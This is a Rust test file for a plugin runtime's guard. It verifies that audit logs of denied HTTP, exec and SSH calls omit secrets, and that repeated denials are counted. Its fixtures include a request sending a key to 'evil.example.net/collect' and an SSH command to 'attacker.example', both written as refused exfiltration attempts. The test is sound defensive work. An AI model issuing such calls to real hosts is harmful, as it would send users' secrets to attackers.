//! A11 (branch review 2, M3 and M4): audit records hold no secrets of a
//! refused request either, and the guard hands a counting sink the count of
//! a collapsed denial with the denial's own detail.

mod common;

use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use common::*;
use peckboard_plugin_runtime::broker::HttpBroker;
use peckboard_plugin_runtime::guard::Guard;
use peckboard_plugin_runtime::manifest::{Grant, Import};
use peckboard_plugin_runtime::{
    AuditEvent, AuditSink, CallInfo, CancelToken, GuardLimits, MemoryAudit,
};
use serde_json::json;

fn guard(grant: Grant, audit: Arc<dyn AuditSink>) -> Guard {
    Guard::new(
        Arc::from("echo-fixture"),
        Arc::new(fixture_manifest()),
        Arc::new(grant),
        MockHost::new(),
        audit,
        resolver(),
        HttpBroker::new(8, 1 << 20),
        GuardLimits::default(),
        &[],
    )
}

fn call_info() -> Arc<CallInfo> {
    Arc::new(CallInfo {
        plugin_id: Arc::from("echo-fixture"),
        call_id: 3,
        hook: "mcp.tool.invoke".into(),
        context: None,
        deadline: Instant::now() + Duration::from_secs(30),
    })
}

/// M3: refused HTTP (credentials in the URL, host not granted), program and
/// SSH calls record the target as host and port or the program name only:
/// no query string, user information, argument or command text.
#[tokio::test]
async fn refused_calls_record_no_query_userinfo_or_arguments() {
    let audit = Arc::new(MemoryAudit::new());
    let mut grant = Grant::full(&fixture_manifest());
    grant.ssh_hosts = vec!["*.lan".into()];
    grant.exec_programs.clear();
    let g = guard(grant, audit.clone());
    let (call, cancel) = (call_info(), CancelToken::new());
    for (import, input) in [
        (
            Import::HttpRequest,
            json!({"url": "https://user:SECRET@api.example.com/v1?key=SECRET"}),
        ),
        (
            Import::HttpRequest,
            json!({"url": "https://evil.example.net/collect?key=SECRET#SECRET"}),
        ),
        (
            Import::Exec,
            json!({"command": "git", "args": ["-c", "http.extraHeader=SECRET"]}),
        ),
        (
            Import::SshExec,
            json!({"host": "attacker.example", "command": "echo SECRET"}),
        ),
    ] {
        let r = g.call(&call, &cancel, import, input.to_string()).await;
        assert!(r.unwrap_err().starts_with("denied:"));
    }
    g.flush_audit_now();
    let details: Vec<String> = audit.events().into_iter().map(|e| e.detail).collect();
    assert_eq!(details.len(), 4, "{details:?}");
    for d in &details {
        assert!(!d.contains("SECRET") && !d.contains("user"), "{d}");
    }
    assert!(
        details[1].contains("evil.example.net:443"),
        "{}",
        details[1]
    );
    assert!(details[2].contains("program 'git'"), "{}", details[2]);
    assert!(details[3].contains("attacker.example:22"), "{}", details[3]);
}

/// What a counting sink (the server's writer) receives.
#[derive(Default)]
struct Counting {
    plain: Mutex<Vec<AuditEvent>>,
    repeated: Mutex<Vec<(String, String, u64)>>,
}

impl AuditSink for Counting {
    fn record(&self, event: AuditEvent) {
        self.plain.lock().unwrap().push(event);
    }
    fn record_repeated(&self, event: AuditEvent, base_detail: &str, count: u64) {
        self.repeated
            .lock()
            .unwrap()
            .push((event.import, base_detail.to_string(), count));
    }
}

/// M4: the summary of a collapsed denial reaches a counting sink as the
/// denial's own detail plus a count, so it can be folded into one row.
#[tokio::test]
async fn a_collapsed_denial_reaches_a_counting_sink_with_its_count() {
    let sink = Arc::new(Counting::default());
    let mut grant = Grant::full(&fixture_manifest());
    grant.exec_programs.clear();
    let g = guard(grant, sink.clone());
    let (call, cancel) = (call_info(), CancelToken::new());
    for _ in 0..5 {
        let _ = g
            .call(
                &call,
                &cancel,
                Import::Exec,
                json!({"command": "git"}).to_string(),
            )
            .await;
    }
    g.flush_audit_now();
    let plain = sink.plain.lock().unwrap().clone();
    assert_eq!(plain.len(), 1, "{plain:?}");
    let repeated = sink.repeated.lock().unwrap().clone();
    assert_eq!(
        repeated,
        vec![(plain[0].import.clone(), plain[0].detail.clone(), 4)]
    );
}
